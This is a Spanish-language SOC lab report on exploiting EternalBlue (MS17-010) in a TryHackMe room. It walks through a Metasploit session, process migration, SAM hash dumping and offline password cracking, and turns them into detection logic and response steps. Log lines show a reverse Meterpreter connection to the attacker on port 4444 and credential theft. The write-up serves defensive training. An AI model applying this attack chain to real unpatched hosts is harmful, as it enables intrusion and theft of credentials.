# LAB-SOC-2026-007 — Explotación de EternalBlue (MS17-010) sobre SMBv1: cadena ofensiva observada y modelo de detección Blue Team

**Fecha:** 2026-12-10 (America/Santiago)
**Entorno:** TryHackMe, sala *Blue*. Atacante Kali `10.67.82.61` → objetivo Windows `10.67.151.107` (`Windows [Version 6.3.9600]` = Server 2012 R2 / 8.1, con SMBv1). **Nota:** la máquina objetivo es de TryHackMe y **no tiene instrumentación propia** (sin Sysmon ni agente Wazuh); la evidencia dura es del **lado atacante**.
**Fuente de la evidencia:** salida de `msfconsole`/Meterpreter y shell de Windows capturadas durante la explotación.
**Severidad asignada:** **Crítica** (RCE remoto no autenticado sobre SMBv1 → `SYSTEM` directo, sin escalada; base de WannaCry/NotPetya).
**Estado:** concluido en el lado ofensivo (sala resuelta 100%). **Detección y validación en BLUELAB: pendientes** (ver §8).

> Caso de estudio ofensivo→defensivo. **Sin flags ni respuestas literales de la sala** (valores, hashes de usuarios y rutas de banderas omitidos). El valor Blue Team está en los IoCs, la detección y la mitigación.

## 1. Resumen

Se explotó **MS17-010 (EternalBlue)** contra un Windows con **SMBv1** habilitado y sin parchar. El exploit provoca corrupción del *pool* no paginado del *kernel* vía SMBv1 y entrega una sesión Meterpreter corriendo como **`NT AUTHORITY\SYSTEM`** sin necesidad de escalar privilegios. Con la sesión establecida se ejecutó la post-explotación completa: estabilización por **inyección de proceso** (`migrate`), **volcado de la SAM** (`hashdump`), **descubrimiento de archivos** por búsqueda recursiva y **crackeo offline** del hash NT de una cuenta local (contraseña presente en un diccionario público, crackeada en segundos).

**Hallazgo principal:** un único host con SMBv1 vivo y sin el parche de marzo 2017 colapsa toda la cadena: de cero a `SYSTEM` y a credenciales locales crackeadas en minutos. El control que lo habría cortado de raíz es el más barato: **parche + baja de SMBv1**.

## 2. Alerta inicial

Ejercicio controlado de intrusión (red team) leído en clave defensiva. Punto de partida: reproducir la cadena de EternalBlue y catalogar **qué huella deja cada fase** para derivar la detección y la mitigación que un SOC N1 debe conocer.

## 3. Evidencia

**Lado atacante — observado en la sala (evidencia dura):**

| Fase | Fuente | Dato relevante (IoC) |
|---|---|---|
| Explotación | Metasploit (`ms17_010_eternalblue`) | `10.67.151.107:445 - SMB1 session setup allocate nonpaged pool success` (×2) → **grooming del pool de SMBv1**, firma clásica de EternalBlue |
| Explotación | Metasploit | `good response status for nx: INVALID_PARAMETER` → interacción anómala con el driver SMBv1 |
| Entrega del payload | Metasploit | `Sending stage (262331 bytes) to 10.67.151.107` |
| Sesión | Meterpreter | `Meterpreter session 1 opened (10.67.82.61:4444 -> 10.67.151.107:49600) at 2026-12-10 14:53:53 +0000` → **conexión reversa al puerto 4444** |
| Estabilización | Meterpreter | `migrate` con reintentos: a procesos `LOCAL SERVICE` → `core_migrate: Operation failed: 1300` (sin privilegio sobre el proceso); éxito al migrar a un proceso `x64` + `SYSTEM` de aplicación |
| Credenciales | Meterpreter | `hashdump` de la SAM; lectura de campos `usuario:RID:LM:NT:::` (una cuenta con NT = hash de contraseña vacía) |
| Descubrimiento | Windows shell `C:\...>` | `dir /s /b c:\flag*.txt` (búsqueda recursiva por nombre) + `type` de las rutas devueltas |
| Error instructivo | Windows shell | `find -f flag1.*` → `FIND: Parameter format not correct` (`find` busca texto, no nombres; se usa `dir /s /b`) |
| Post-crackeo | Kali (`john`) | hash NT crackeado con `--format=nt` + `rockyou` en segundos → contraseña débil |

**Lado defensor — NO observado en esta sala.** El objetivo es de TryHackMe y carece de Sysmon y agente Wazuh, así que **no hay alertas reales** que citar. La detección de §6 es **lógica de ingeniería de detección**, a validar en BLUELAB (§8).

## 4. Análisis

- **Hipótesis principal (confirmada por la evidencia):** explotación de MS17-010/EternalBlue sobre SMBv1, con post-explotación completa hasta robo y crackeo de credenciales.
- **Por qué `SYSTEM` sin escalar:** EternalBlue ejecuta código a nivel de *kernel* (corrupción del *pool*), por lo que la sesión nace con el máximo privilegio. No hay fase de *privilege escalation*.
- **Por qué el `migrate` falló al principio (error 1300):** se intentó migrar a procesos `LOCAL SERVICE` (menor privilegio). Migrar hacia abajo lo deniega Windows. Criterio correcto: proceso `x64` + `NT AUTHORITY\SYSTEM`, preferible uno de aplicación (no un `svchost` de servicio, más protegido).
- **Por qué el crackeo fue inmediato:** NTLM no usa *salt* y es rapidísimo de calcular; con la contraseña en `rockyou`, John la revienta en segundos → **política de contraseñas insuficiente**.
- **Causa raíz:** SMBv1 habilitado + ausencia del parche MS17-010. Todo lo demás es consecuencia.

## 5. MITRE ATT&CK

Técnicas **demostradas** en la evidencia (lado atacante):

- **T1210 — Exploitation of Remote Services:** EternalBlue sobre SMBv1.
- **T1055 — Process Injection:** `migrate` a un proceso SYSTEM.
- **T1003.002 — OS Credential Dumping: Security Account Manager:** `hashdump` de la SAM.
- **T1083 — File and Directory Discovery:** `dir /s /b` recursivo para ubicar el botín.
- **T1110.002 — Brute Force: Password Cracking:** crackeo offline del hash NT con John.

## 6. Detección (propuesta — a validar en BLUELAB)

```text
Fuente esperada: Sysmon + Security/SMB logs del endpoint, vía Wazuh.

1) Uso de SMBv1 (la señal más barata y potente):
   - SMBv1 debería ser CERO en un parque 2026. Cualquier negociación SMBv1 = alerta.
   - Windows: evento 'SMB1 access' (auditoría de SMBv1) / contador de SMBv1.
   - Red: patrón de paquetes MS17-010 (grooming del pool), inestabilidad/BSOD del host.

2) Conexión reversa de post-explotación:
   - Sysmon EID 3 (NetworkConnect) saliente a puerto no estándar (4444 clásico)
     desde un proceso que normalmente no sale a la red.

3) Inyección de proceso (migrate):
   - Sysmon EID 8 (CreateRemoteThread) y EID 10 (ProcessAccess) sobre procesos SYSTEM/lsass.

4) Volcado de la SAM (hashdump):
   - Acceso a la SAM / a LSASS; correlacionar EID 10 → lsass.exe.

5) Descubrimiento masivo (dir /s /b):
   - Ráfaga de lecturas recursivas / acceso secuencial en System32\config y perfiles → T1083.

Correlación de alta fidelidad: SMBv1 entrante anómalo → creación de proceso hijo inusual
→ conexión saliente a 4444 → acceso a lsass/SAM. La cadena completa, no un evento suelto.
```

Falsos positivos esperados: sistemas legacy que aún usan SMBv1 (impresoras/NAS viejos). Mitigación del FP: inventariar y migrar/aislar esos equipos — no silenciar la alerta.

## 7. Respuesta

- **Contención:** aislar el host comprometido de la red (el payload corre como SYSTEM; asumir control total).
- **Erradicación:** reconstruir el host (un SYSTEM comprometido no se "limpia" con confianza); **rotar todas las credenciales** volcadas de la SAM.
- **Recuperación:** aplicar MS17-010, deshabilitar SMBv1, reincorporar con monitoreo reforzado.
- **En un entorno real**, ante indicios: buscar logons posteriores con las cuentas crackeadas (movimiento lateral), revisar creación de servicios/tareas y conexiones salientes a IPs de atacante.

## 8. Lecciones y pendientes

- **De cero a SYSTEM sin escalar:** EternalBlue entrega el máximo privilegio directo; por eso MS17-010 fue la base de WannaCry/NotPetya. Parche + baja de SMBv1 cortan toda la cadena.
- **Leer el error del `migrate`:** `1300` = sin privilegio sobre el proceso destino → revisar columnas `User` (SYSTEM) y `Arch` (x64) **antes** de migrar.
- **Contraseña débil = crackeo en segundos:** NTLM sin salt + diccionario estándar. Hallazgo para informe: política de contraseñas insuficiente (T1110).
- **Pendientes:**
  1. **Validar la detección en BLUELAB.** MS17-010 requiere un host SMBv1 vulnerable; `LAB-DC01`/`LAB-CLIENT01` (Server 2022 / Win 11) no lo son por defecto. Alternativa realista: **validar las reglas de detección de las fases reproducibles** en el lab (conexión reversa a 4444, `migrate` EID 8/10, acceso a LSASS/SAM, `dir /s /b` T1083) usando un compromiso por otra vía (ej. el PsExec del [LAB-SOC-2026-006](LAB-SOC-2026-006-psexec-lateral-movement-defensa-en-profundidad.md)), ya que esas detecciones son comunes a toda post-explotación Meterpreter.
  2. **Auditoría de SMBv1:** confirmar que el SIEM alerta ante cualquier uso de SMBv1 en el parque. Si no hay regla, crearla — es la detección más barata de este caso.
  3. Cruce con la guía de la sala: [06-formacion/tryhackme/blue-eternalblue-guia-soc.md](../06-formacion/tryhackme/blue-eternalblue-guia-soc.md).
